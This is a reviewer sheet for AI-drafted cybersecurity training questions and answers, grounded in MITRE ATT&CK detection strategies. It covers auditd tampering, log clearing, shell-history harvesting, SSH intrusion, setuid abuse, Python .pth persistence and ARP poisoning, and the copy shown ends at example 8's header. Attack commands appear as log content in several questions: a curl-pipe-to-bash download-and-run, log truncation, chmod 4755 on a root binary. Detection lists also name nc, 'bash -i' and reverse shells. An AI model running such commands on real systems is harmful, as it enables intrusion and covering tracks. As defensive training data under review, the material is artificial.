# Review sheet: batch9_linux_network_ai.jsonl

**Reviewer: Yassin Lahssini** · Draft author: Claude

For each example: read the question and answer, open the source link, and check every claim.
Then fill in the block at the bottom of the example. Keep each answer on the same line.

- `DECISION: approve` means every claim is checked AND the license shown is OK.
- `DECISION: reject` means drop it. `DECISION: fix` means tell Claude what to change.
- Leave DECISION empty to decide later (it stays pending).
- ACCURACY / EVIDENCE / CLARITY: 1-5. Approval needs 4 or more on all three.
- NOTES: what you checked, in your own words (required).

---

## About this sheet (batch 9, Linux, network, cloud and AI, 2026-12-03)

- Every answer below is an **AI-generated draft (Claude), pending your review**. Nothing here is approved, and the labels are suggestions.
- **Focus:** the thinnest categories: Linux, network, cloud incident response and AI security, mostly as log-analysis questions.
- **Sources (already collected, no new source):** 15 MITRE ATT&CK v20.1 detection strategies and 5 OWASP cheat sheets (commit `7af0ef1b745f1a38ce905c00c5a592d5b3a515a9`, CC BY-SA 4.0), 20 distinct documents, 5 reused. None is in the held-out set.
- **Categories:** linux_security 6, network_security 5, ai_security 4, incident_response 3, identity_security 1, cryptography 1.
- **Quotes:** all 85 quotes were found in the pinned record text (84 word for word, 1 after normalization).
- **Checker (`candidates.py check`):** 0 FAIL, 5 FLAG, all "same document as ... (same split group)". A first build also flagged the documentation address 198.51.100.53 as a version number; that answer now says "that DNS server" instead.
- **Held-out check:** 64 questions | drafts sharing a held-out document or key: none | highest 5-gram 0.007, highest text ratio 0.3. Closest current training question: 0.03 (cyber-wifscoped-001 vs cyber-wif-001).
- **Dataset check on these 20 alone:** 0 FAIL, 1 small-sample warning (5 of 6 answers that open with "Yes" are insecure). It does not appear over the whole dataset; no question was reworded to hide it.
- **Tests in the answers are proposed.** Claude did not run any of them.
- Suggested verdicts: insecure 8, secure 5, not enough info 4, partial 3.

### Balance projection (hypothetical, not a result)

Only if all 20 are approved as written and their suggested labels are later accepted, the dataset check over the 150 current examples plus these 20 would give: 170 examples, 0 FAIL, 0 WARN (secure 45 of 170 = 26%, not enough info 24 of 170 = 14%).

A correct label must not be changed to improve these numbers.

## 1. cyber-auditmaint-001

**linux_security / intermediate / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0062 Detection Strategy for Disable or Modify Linux Audit System Log](https://attack.mitre.org/detectionstrategies/DET0062)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Status: AI-generated draft (Claude, 2026-12-03), pending your review.
- **Revision 1 drafted (2026-12-03)** after your fix request recorded in the box below: `batch9_linux_network_ai_fixes.jsonl`. Review it in `batch9_review_form_2026-12-03_fixes.md`.
- Topic: auditd stopped in a patch window by the expected account.
- Primary source: [MITRE ATT&CK DET0062 Detection Strategy for Disable or Modify Linux Audit System Log](https://attack.mitre.org/detectionstrategies/DET0062) (MITRE ATT&CK v20.1, record `f4a888dc5144…`). Ctrl+F claim 1: "Disabling or modifying the Linux Audit system through process termination (auditd killed), service management (systemctl stop auditd), or tampering with rule/configuration files (/etc/audit/audit.rules, audit.conf).".

- Not backed by a quote (judge this yourself): Alerting when auditd stays down longer than needed; "nothing was recorded during those three minutes" (follows from auditd being stopped).
- Concern: Secure only as described: it relies on the stated account, ticket and unchanged rule files.
- Test in the answer: proposed; Claude did not run it.
- Suggested verdict label (Claude draft, pending you): secure · yes = problem · no.

### Question

Our SIEM flagged this on a Linux web server: at 02:04 `systemctl stop auditd` ran, and auditd started again at 02:07. The command came from our configuration-management service account during the monthly patch window, the change ticket lists an audit package upgrade on that host, the audit rule files did not change, and the configuration-management run log shows only the package upgrade in those three minutes. Should we treat this as tampering with the audit log?

### Answer

No, as described this matches the routine exception ATT&CK's detection strategy builds in. DET0062 looks for auditd being stopped or killed, or its rule and configuration files being changed, especially when that lines up with privileged activity and a gap in the audit log. It also tells you to exclude legitimate administrative service stops during system maintenance. Here the stop came from the expected service account, inside the patch window, with a matching ticket, and the rule files did not change.

Keep it that way:
- Alert when auditd stays down longer than the maintenance step needs, or stops outside a window or from another account.
- Compare the audit rules after the restart with your baseline, since the strategy also watches `/etc/audit/audit.rules` and `audit.conf`.
- Remember that nothing was recorded during those three minutes; the configuration-management log is your only record of them.

Test: in staging, stop auditd outside a maintenance window from a different account and confirm the alert fires; repeat inside the window from the service account and confirm it is suppressed.

### Claims to check against the source

1. **Claim:** Signal: stopping auditd or changing its rules
   **Source says:** "Disabling or modifying the Linux Audit system through process termination (auditd killed), service management (systemctl stop auditd), or tampering with rule/configuration files (/etc/audit/audit.rules, audit.conf)."

2. **Claim:** Correlate with privileged execution and log gaps
   **Source says:** "Defender view: suspicious execution of auditctl/systemctl commands, file modifications to audit rules, or sudden absence of audit logs correlated with privileged execution."

3. **Claim:** Exclude maintenance stops
   **Source says:** "ServiceWhitelist: Exclude legitimate administrative service stops during system maintenance."

4. **Claim:** Correlate in short succession
   **Source says:** "TimeWindow: Correlate suspicious commands, file modifications, and audit log gaps in short succession."

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Keep the maintenance verdict. Remove the claim that nothing was recorded and the configuration-management log is the only evidence. Check the audit gap and available independent logs. Correct the daemon configuration filename to `/etc/audit/auditd.conf`. The proposed suppression test should require the matching host, approved change, actor, and expected restart. [Linux auditd manual](https://man7.org/linux/man-pages/man8/auditd.8.html) · [MITRE DET0062](https://attack.mitre.org/detectionstrategies/DET0062/)
```

---

## 2. cyber-logclear-001

**linux_security / intermediate / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0520 Behavioral Detection of Log File Clearing on Linux and macOS](https://attack.mitre.org/detectionstrategies/DET0520)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Status: AI-generated draft (Claude, 2026-12-03), pending your review.
- Topic: auth.log truncated after an SSH session.
- Primary source: [MITRE ATT&CK DET0520 Behavioral Detection of Log File Clearing on Linux and macOS](https://attack.mitre.org/detectionstrategies/DET0520) (MITRE ATT&CK v20.1, record `a7ef774632e0…`). Ctrl+F claim 1: "Detects log-clearing behavior by correlating suspicious command execution targeting log files under /var/log/, anomalous deletions or truncations of system logs, and unusual child processes (e.g., shell pipelines or redirections).".

- Not backed by a quote (judge this yourself): The response steps (preserve, disable keys) are standard incident handling; forwarded copies are assumed only "if you have them".
- Concern: None.
- Test in the answer: proposed; Claude did not run it.
- Suggested verdict label (Claude draft, pending you): insecure · yes = problem · yes.

### Question

On a Linux API server, an SSH session for the account `deploy` began at 03:10. At 03:14, auditd recorded `sh -c ': > /var/log/auth.log'` and a truncation of `/var/log/syslog` from that session. Logrotate runs at 06:25 and did not run that night, and nobody on the team was working. Does this look like someone hiding their tracks?

### Answer

Yes, this is the Linux pattern ATT&CK's log-clearing detection strategy describes: commands aimed at log files under `/var/log/`, unusual truncation of system logs, and a shell redirection doing it. Emptying `auth.log` removes the record of how that session signed in, and no rotation or maintenance explains it. Treat the server and the `deploy` account as possibly compromised.

What to do:
- Preserve what's left first: copy the remaining logs, the auditd records and any copies already forwarded off the host.
- Use forwarded copies, if you have them, to see the session's source address and what it did.
- Disable the `deploy` account's SSH keys on all hosts until you know how it was used, and review where else it can sign in.
- Raise this alert's severity when the target is `auth.log` or the user is privileged, as the strategy suggests for sensitive users.

Test, after cleanup: in staging, truncate a log file from a test SSH session and confirm the alert fires within your correlation window and that the forwarded copy still holds the removed lines.

### Claims to check against the source

1. **Claim:** Linux log clearing signal
   **Source says:** "Detects log-clearing behavior by correlating suspicious command execution targeting log files under /var/log/, anomalous deletions or truncations of system logs, and unusual child processes (e.g., shell pipelines or redirections)."

2. **Claim:** Monitored paths include auth.log
   **Source says:** "LogFilePathPattern: Regex pattern used to match monitored log file paths (e.g., /var/log/auth.log)."

3. **Claim:** Higher severity for some users
   **Source says:** "UserContext: User or group (e.g., root) that should trigger higher severity detection."

### Your review

```
DECISION: approve
ACCURACY: 4
EVIDENCE: 5
CLARITY: 5
NOTES: The SSH-linked truncations and absence of the expected rotation support suspected concealment. The answer correctly directs the responder to preserve surviving local and forwarded records. [MITRE DET0520](https://attack.mitre.org/detectionstrategies/DET0520/)
```

---

## 3. cyber-bashhistory-001

**linux_security / intermediate / uncertainty**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0385 Detect Access and Parsing of .bash_history Files for Credential Harvesting](https://attack.mitre.org/detectionstrategies/DET0385)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Status: AI-generated draft (Claude, 2026-12-03), pending your review.
- **Revision 1 drafted (2026-12-03)** after your fix request recorded in the box below: `batch9_linux_network_ai_fixes.jsonl`. Review it in `batch9_review_form_2026-12-03_fixes.md`.
- Topic: nightly root cron job reading other users' shell history.
- Primary source: [MITRE ATT&CK DET0385 Detect Access and Parsing of .bash_history Files for Credential Harvesting](https://attack.mitre.org/detectionstrategies/DET0385) (MITRE ATT&CK v20.1, record `e20c0d7d4507…`). Ctrl+F claim 1: "A process outside of interactive shell context reads ~/.bash_history directly (e.g., using cat, less, grep), often shortly after privilege escalation or user switch (su/sudo).".

- Not backed by a quote (judge this yourself): The alternative explanation (a forgotten audit or backup script) and the triage steps are reasoning.
- Concern: Can't-tell verdict.
- Test in the answer: proposed; Claude did not run it.
- Suggested verdict label (Claude draft, pending you): not enough info · yes = problem · —.

### Question

auditd on one of our Linux servers shows `cat /home/alice/.bash_history` and `cat /home/bob/.bash_history` running every night at 02:00 as root. The parent process is `python3`, started by cron. Nobody on the current team remembers adding it, and the output goes to a file in `/var/tmp`. Is someone harvesting secrets from shell history?

### Answer

I can't tell yet. ATT&CK's detection strategy for this treats a process outside an interactive shell reading `~/.bash_history` directly as the signal, especially after a user switch or privilege escalation and when followed by writes to new files. Your case has two of those: a non-shell parent reading other users' history, and output written to `/var/tmp`. But a forgotten audit or backup script would look the same, and people do type secrets into commands, so the copy needs protecting either way.

To answer, I would need:
- The cron entry, its owner, when it was added, and the Python script it runs.
- What the file in `/var/tmp` contains, who can read it, and whether anything sends it off the host.
- Whether other hosts run the same job.

Test, for triage: read the script and check the output file's permissions, then search cron and your configuration management for who added the job. If no one can account for it, handle it as credential theft: remove the job and its output, and rotate any secrets found in those histories.

### Claims to check against the source

1. **Claim:** Non-shell process reading bash history
   **Source says:** "A process outside of interactive shell context reads ~/.bash_history directly (e.g., using cat, less, grep), often shortly after privilege escalation or user switch (su/sudo)."

2. **Claim:** Often followed by writes to new locations
   **Source says:** "This may be followed by credential scanning in memory or file writes to new locations."

3. **Claim:** File creation after history access
   **Source says:** "auditd:SYSCALL write or create file after .bash_history access"

4. **Claim:** Scope by privileged or service accounts
   **Source says:** "UserContext: Filter by users with elevated privileges or service accounts"

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Identify `cat` as the reader and Python as its parent. An unexplained job warrants investigation. Preserve the job, script, metadata, and restricted evidence before cleanup. Scope rotation to potentially exposed secrets and avoid copying sensitive history into tickets. [MITRE DET0385](https://attack.mitre.org/detectionstrategies/DET0385/) · [NIST forensic guidance](https://csrc.nist.gov/pubs/sp/800/86/final)
```

---

## 4. cyber-sshpost-001

**linux_security / intermediate / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0596 Behavioral Detection of Remote SSH Logins Followed by Post-Login Execution](https://attack.mitre.org/detectionstrategies/DET0596)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Status: AI-generated draft (Claude, 2026-12-03), pending your review.
- **Revision 1 drafted (2026-12-03)** after your fix request recorded in the box below: `batch9_linux_network_ai_fixes.jsonl`. Review it in `batch9_review_form_2026-12-03_fixes.md`.
- Topic: SSH from a new address, then download, decode and run.
- Primary source: [MITRE ATT&CK DET0596 Behavioral Detection of Remote SSH Logins Followed by Post-Login Execution](https://attack.mitre.org/detectionstrategies/DET0596) (MITRE ATT&CK v20.1, record `f3f5669976b5…`). Ctrl+F claim 1: "SSH login from a remote system (via sshd), followed by user context execution of suspicious binaries or privilege escalation behavior.".

- Not backed by a quote (judge this yourself): The response steps are standard incident handling.
- Concern: The question contains a download-and-run command line as log content only.
- Test in the answer: proposed; Claude did not run it.
- Suggested verdict label (Claude draft, pending you): insecure · yes = problem · yes.

### Question

Our sign-in log shows an SSH login as `admin` on a Linux web server from 203.0.113.77, an address that has never connected before. Within 30 seconds, auditd recorded `curl -s https://203.0.113.77/i.sh | bash`, then `base64 -d` writing a file to `/tmp`, then `chmod +x` on that file. Our admins normally connect through the bastion host. Is this an intrusion?

### Answer

Yes, treat it as one. ATT&CK's detection strategy for SSH looks for a login from a remote system followed by suspicious binaries or privilege escalation in that user's context, within a short correlation window such as 60 seconds, and its examples of unusual commands after SSH include `base64` and `curl`. Here a never-seen address bypassed your bastion, signed in as `admin`, and within half a minute ran a downloaded script, decoded a file and made it executable. Routine admin work doesn't look like that.

What to do:
- Isolate the server, preserve its disk, memory if you can, and logs, and identify the file in `/tmp` without running it.
- Disable the `admin` account's keys, find out how its credential was obtained, and check every host that trusts it.
- Allow SSH only from the bastion, and review other connections from that address.

Test, after cleanup: from a test address outside the bastion, sign in to a staging host and run a harmless command from your suspicious-command list; confirm the alert fires within the window.

### Claims to check against the source

1. **Claim:** SSH login followed by suspicious execution
   **Source says:** "SSH login from a remote system (via sshd), followed by user context execution of suspicious binaries or privilege escalation behavior."

2. **Claim:** Correlation window
   **Source says:** "TimeWindow: Defines correlation window from login to first post-SSH process (e.g., 60s)"

3. **Claim:** Unusual binaries after SSH
   **Source says:** "SuspiciousProcessList: List of binaries considered unusual in SSH context (e.g., nc, base64, bash -i)"

4. **Claim:** Suspicious keywords include curl
   **Source says:** "CommandLineKeywords: Suspicious terms like reverse shells, base64, curl"

5. **Claim:** Accounts of interest
   **Source says:** "UsernameFilter: Accounts of interest for SSH logins (e.g., root, admin)"

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Keep the urgent response. Tie the process records to the SSH session and distinguish the observed commands from confirmed download success or script effects. Verify which credential authenticated the session. After bastion enforcement, direct SSH should be denied. Test the post-login analytic separately with synthetic, linked records. [MITRE DET0596](https://attack.mitre.org/detectionstrategies/DET0596/)
```

---

## 5. cyber-setuidchmod-001

**linux_security / advanced / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0351 Unix-like File Permission Manipulation Behavioral Chain Detection Strategy](https://attack.mitre.org/detectionstrategies/DET0351)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Status: AI-generated draft (Claude, 2026-12-03), pending your review.
- **Revision 1 drafted (2026-12-03)** after your fix request recorded in the box below: `batch9_linux_network_ai_fixes.jsonl`. Review it in `batch9_review_form_2026-12-03_fixes.md`.
- Topic: CI account sets setuid on a root binary, then reads /etc/shadow.
- Primary source: [MITRE ATT&CK DET0351 Unix-like File Permission Manipulation Behavioral Chain Detection Strategy](https://attack.mitre.org/detectionstrategies/DET0351) (MITRE ATT&CK v20.1, record `d6183e031347…`). Ctrl+F claim 1: "Linux permission escalation behavioral chain: (1) Process creation of permission modification utilities (chmod, chown, chgrp, setfacl) with suspicious parameters indicating privilege escalation intent".

- Not backed by a quote (judge this yourself): "The binary now runs as its owner, root" (setuid behavior, not in the record).
- Concern: None.
- Test in the answer: proposed; Claude did not run it.
- Suggested verdict label (Claude draft, pending you): insecure · yes = safe · no.

### Question

auditd on a build server shows the CI account `ci-runner` running `sudo chmod 4755 /usr/sbin/backup-helper`, a root-owned binary, at 23:41. Two minutes later, `backup-helper` ran with an effective user ID of 0 while the real user was `ci-runner`, and read `/etc/shadow`. Our CI jobs never change file permissions outside their workspace. Can we ignore this as normal CI activity?

### Answer

No, it looks like a privilege-escalation attempt. ATT&CK's detection strategy for Unix permission changes describes a chain: a permission utility run with suspicious parameters, then file access or execution from the modified location. Mode 4755 sets the setuid bit and is in its default list of suspicious values, and `/usr/sbin` is one of its critical system paths. The binary now runs as its owner, root, for whoever starts it, and two minutes later `ci-runner` used it to read `/etc/shadow`. A CI account that never touches permissions outside its workspace has no reason to do this.

What to do:
- Remove the setuid bit, preserve the binary and the logs, and treat the build server as compromised.
- Find out how `ci-runner` could run `sudo chmod`, and restrict its sudo rights to nothing or to exact commands.
- Rotate credentials that root on this server could read, and review recent builds and artifacts it produced.

Test, after cleanup: in staging, have a non-administrator account run `chmod 4755` on a test file under a critical path and confirm the alert fires; confirm `ci-runner` can no longer run `sudo chmod`.

### Claims to check against the source

1. **Claim:** Permission utility with suspicious parameters
   **Source says:** "Linux permission escalation behavioral chain: (1) Process creation of permission modification utilities (chmod, chown, chgrp, setfacl) with suspicious parameters indicating privilege escalation intent"

2. **Claim:** Followed by use of the modified location
   **Source says:** "(4) Temporal correlation with subsequent file access or process execution from modified locations"

3. **Claim:** 4755 is a suspicious value
   **Source says:** "SuspiciousPermissionValues: Octal permission values indicating potential malicious intent - customize based on organizational security policy (default: 777, 755, 4755, 2755, 1755 for sticky/setuid/setgid)"

4. **Claim:** Critical paths include /usr/sbin
   **Source says:** "CriticalSystemPaths: Linux filesystem paths requiring enhanced permission change monitoring - adapt to environment-specific critical directories (/etc, /usr/bin, /usr/sbin, /var, /opt, /root, /boot)"

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: The observed effective UID of 0 supports the incident verdict. Qualify the claim about what happens for every future caller. Preserve the binary’s original ownership, mode, and hash before changing it when feasible. Use synthetic successful permission-change and execution records for the positive test, with a denied permission change as a separate case. [Linux `chmod` semantics](https://man7.org/linux/man-pages/man2/chmod.2.html) · [Linux execution credentials](https://man7.org/linux/man-pages/man2/execve.2.html)
```

---

## 6. cyber-pthhook-001

**linux_security / advanced / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0258 Linux Python Startup Hook Persistence via .pth and Customize Files (T1546.018)](https://attack.mitre.org/detectionstrategies/DET0258)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Status: AI-generated draft (Claude, 2026-12-03), pending your review.
- **Revision 1 drafted (2026-12-03)** after your fix request recorded in the box below: `batch9_linux_network_ai_fixes.jsonl`. Review it in `batch9_review_form_2026-12-03_fixes.md`.
- Topic: Python .pth startup hook after a pip install.
- Primary source: [MITRE ATT&CK DET0258 Linux Python Startup Hook Persistence via .pth and Customize Files (T1546.018)](https://attack.mitre.org/detectionstrategies/DET0258) (MITRE ATT&CK v20.1, record `595a5519b636…`). Ctrl+F claim 1: "Defender observes unauthorized modification or creation of Python hook files such as `.pth`, `sitecustomize.py`, or `usercustomize.py` in Python `site-packages`, `dist-packages`, or user paths.".

- Not backed by a quote (judge this yourself): That Python runs `.pth` lines beginning with `import` at startup (Python behavior, not in the record); "install into per-project virtual environments".
- Concern: None.
- Test in the answer: proposed; Claude did not run it.
- Suggested verdict label (Claude draft, pending you): insecure · yes = problem · yes.

### Question

After a developer ran `pip install` for a little-known package on a shared Linux build box, a new file `zz_init.pth` appeared in `/usr/lib/python3/dist-packages`. It contains one line starting with `import os;` that runs a command. Since then, every `python3` process on that box, including cron jobs, opens an outbound HTTP connection to an unfamiliar host before doing its normal work. Is this a problem?

### Answer

Yes, this looks like persistence through a Python startup hook. ATT&CK's detection strategy for Linux watches for new or changed `.pth`, `sitecustomize.py` or `usercustomize.py` files in `site-packages` or `dist-packages`, correlated with unexpected interpreter runs and outbound connections started by Python. Python runs `.pth` lines that begin with `import` each time the interpreter starts, so this command runs inside every Python process on the box, including your cron jobs, which matches the new outbound traffic.

What to do:
- Isolate the build box, preserve the `.pth` file and the package, and block the unfamiliar host.
- Remove the package and the hook, and check other hosts and images for the same file.
- Rotate credentials that Python jobs on that box could read, and review recent build outputs.
- Install packages into per-project virtual environments rather than the system interpreter.

Test, after cleanup: create a harmless test `.pth` file in a staging `site-packages` and confirm your file-change alert fires, and that a staging `python3` run no longer contacts the host.

### Claims to check against the source

1. **Claim:** Hook files in site-packages or dist-packages
   **Source says:** "Defender observes unauthorized modification or creation of Python hook files such as `.pth`, `sitecustomize.py`, or `usercustomize.py` in Python `site-packages`, `dist-packages`, or user paths."

2. **Claim:** Correlated with interpreter runs and outbound connections
   **Source says:** "This is often correlated with subsequent unexpected interpreter execution (e.g., python3 running without user interaction), changes in interpreter behavior (e.g., malicious imports), and outbound connections initiated from Python."

3. **Claim:** Outbound HTTP from Python
   **Source says:** "NSM:Flow http::request: Outbound HTTP initiated by Python interpreter"

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Limit the startup claim to interpreters that process the affected site directory. Check the deployed Python version. Python 3.15 documents changed handling of executable `.pth` lines when a matching `.start` file exists. Keep the observed outbound connections as incident evidence. Use an inert file fixture or synthetic file event to test detection. [Python `site` documentation](https://docs.python.org/3.15/library/site.html)
```

---

## 7. cyber-arpgateway-001

**network_security / intermediate / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0387 Detect ARP Cache Poisoning Across Linux, Windows, and macOS](https://attack.mitre.org/detectionstrategies/DET0387)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Status: AI-generated draft (Claude, 2026-12-03), pending your review.
- **Revision 1 drafted (2026-12-03)** after your fix request recorded in the box below: `batch9_linux_network_ai_fixes.jsonl`. Review it in `batch9_review_form_2026-12-03_fixes.md`.
- Topic: gateway address mapped to a desktop MAC.
- Primary source: [MITRE ATT&CK DET0387 Detect ARP Cache Poisoning Across Linux, Windows, and macOS](https://attack.mitre.org/detectionstrategies/DET0387) (MITRE ATT&CK v20.1, record `7400247808a6…`). Ctrl+F claim 1: "Detects suspicious gratuitous ARP responses or inconsistent IP-to-MAC mappings using auditd and packet capture. Behavioral focus is on unsolicited replies overriding legitimate ARP ownership.".

- Not backed by a quote (judge this yourself): Switch ARP inspection and the exposure of unencrypted traffic are general network knowledge, not in the record.
- Concern: Question worded "yes = safe" with answer "No". Uses a documentation address (192.0.2.1).
- Test in the answer: proposed; Claude did not run it.
- Suggested verdict label (Claude draft, pending you): insecure · yes = safe · no.

### Question

Our network sensor on the office VLAN reports that the default gateway, 192.0.2.1, now resolves to the MAC address of a desktop PC, and that PC has been sending unsolicited ARP replies for the gateway's address every second for ten minutes. Several laptops' ARP caches show the PC's MAC for the gateway. Is the laptops' traffic still going straight to the gateway?

### Answer

No, their traffic now goes to that PC first: this is ARP cache poisoning. ATT&CK's detection strategy flags unsolicited, gratuitous ARP replies that override legitimate IP-to-MAC ownership, and compares the gateway's MAC with an expected baseline; a gateway address mapped to a desktop's MAC is exactly that deviation. With the laptops' caches poisoned, that PC sits in the middle and can read or alter anything that isn't encrypted, such as plain HTTP traffic to internal sites.

What to do:
- Disconnect the PC and preserve it for investigation.
- Clear the ARP caches on affected hosts and confirm the gateway's real MAC is back.
- Turn on your switches' ARP inspection if they support it, and alert when the gateway's MAC differs from its baseline.
- Treat credentials and session cookies sent unencrypted during those ten minutes as exposed.

Test, after cleanup: in an isolated lab VLAN, send gratuitous ARP replies for a test gateway from a test host and confirm the sensor alerts above your threshold.

### Claims to check against the source

1. **Claim:** Gratuitous ARP replies overriding ownership
   **Source says:** "Detects suspicious gratuitous ARP responses or inconsistent IP-to-MAC mappings using auditd and packet capture. Behavioral focus is on unsolicited replies overriding legitimate ARP ownership."

2. **Claim:** Gateway MAC baseline
   **Source says:** "TrustedGatewayMAC: Expected MAC address for default gateways; deviations may indicate poisoning."

3. **Claim:** Alert threshold
   **Source says:** "AlertThreshold: Number of anomalous ARP packets per second before triggering detection."

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Scope the verdict to affected hosts’ IPv4 traffic routed through that gateway. The false mapping directs frames to the desktop’s MAC. It does not establish that the desktop forwarded, captured, or modified them. Use a synthetic gateway-mapping change or a recorded sensor trace for the alert test. [MITRE DET0387](https://attack.mitre.org/detectionstrategies/DET0387/) · [RFC 826](https://www.rfc-editor.org/rfc/rfc826)
```

---

## 8. cyber-dhcprogue-001

**network_security / beginner / log_analysis**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0468 Detect DHCP Spoofing Across Linux, Windows, and macOS](https://attack.mitre.org/detectionstrategies/DET0468)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


